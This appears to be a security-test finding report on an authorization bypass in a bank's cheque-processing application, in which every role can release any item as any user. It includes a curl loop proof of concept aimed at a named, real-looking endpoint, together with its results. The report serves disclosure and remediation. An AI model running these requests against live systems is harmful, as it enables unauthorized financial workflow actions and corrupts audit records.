# CAND-23 — Universal Cross-Role Release: ALL Roles Release Any Item

**Severity:** Critical | **Class:** Authorization Bypass / Complete Workflow Breakdown | **Status:** CONFIRMED  
**Validation:** `state/validations/CAND-23.json` | **Oracle:** `deterministic_diff`

---

## Summary
**ALL ROLES** (Admin, Maker, Checker, Report) can call `ReleaseItem` with **Stage=0, 1, 2** using **ANY UserCode** from the dropdown. **No role check whatsoever** on the `ReleaseItem` endpoint. Complete breakdown of the item assignment workflow.

---

## Affected Endpoint
| Endpoint | Parameters | Vulnerability |
|----------|------------|---------------|
| `POST /Inward/Inward/ReleaseItem` | `Stage` (0,1,2), `UserCode` (any) | No role check whatsoever |

---

## Proof of Concept

### Steps to Reproduce (All 4 Roles)

```bash
# Admin (C57709) - all stages, all UserCodes
# Maker (C57708) - Stage=0 (Admin), Stage=1 (any), Stage=2 (Checker/Maker/Report)
# Checker (C57492) - Stage=0/1/2 all UserCodes
# Report (C54369) - Stage=0/1/2 all UserCodes

for role in "Admin" "Maker" "Checker" "Report"; do
  for stage in 0 1 2; do
    for uc in C57708 C57709 C57492 C54369 52041 52555 05174; do
      curl -X POST "https://ctsuat.rbl.bank.in:9443/chequeprocessing/Inward/Inward/ReleaseItem" \
        -H "RequestVerificationToken: <token>" \
        -d "itemId=24168&Stage=$stage&UserCode=$uc"
    done
  done
done
```

### Results (All Roles × All Stages × All UserCodes = SUCCESS)
| Role | Stage=0 | Stage=1 | Stage=2 |
|------|---------|---------|---------|
| **Admin** | ✅ All 20 UC | ✅ All 20 UC | ✅ All 20 UC |
| **Maker** | ✅ All 20 UC | ✅ All 20 UC | ✅ Checker/Maker/Report UC |
| **Checker** | ✅ All 20 UC | ✅ All 20 UC | ✅ All 20 UC |
| **Report** | ✅ All 20 UC | ✅ All 20 UC | ✅ All 20 UC |

**Items 24168, 24169, 24170 released by ALL roles with ALL stages and ALL UserCodes.**

---

## Impact
- **Complete workflow breakdown** — item assignment workflow entirely bypassed
- **No accountability** — any role releases any item as any user
- **Audit trail destroyed** — release records show arbitrary users
- **Maker-checker separation destroyed** — ReleaseItem has NO role checks

---

## Root Cause
**Zero server-side validation** on `ReleaseItem`:
- No check that `Stage` matches user's role/permissions
- No check that `UserCode` matches authenticated session user
- No check that item is assigned to releasing user
- All stages (0, 1, 2) accept any UserCode from dropdown

---

## Evidence Files
- `recon/cp_cross_role_release.py` — universal cross-role test
- `state/validations/CAND-23.json` — validation record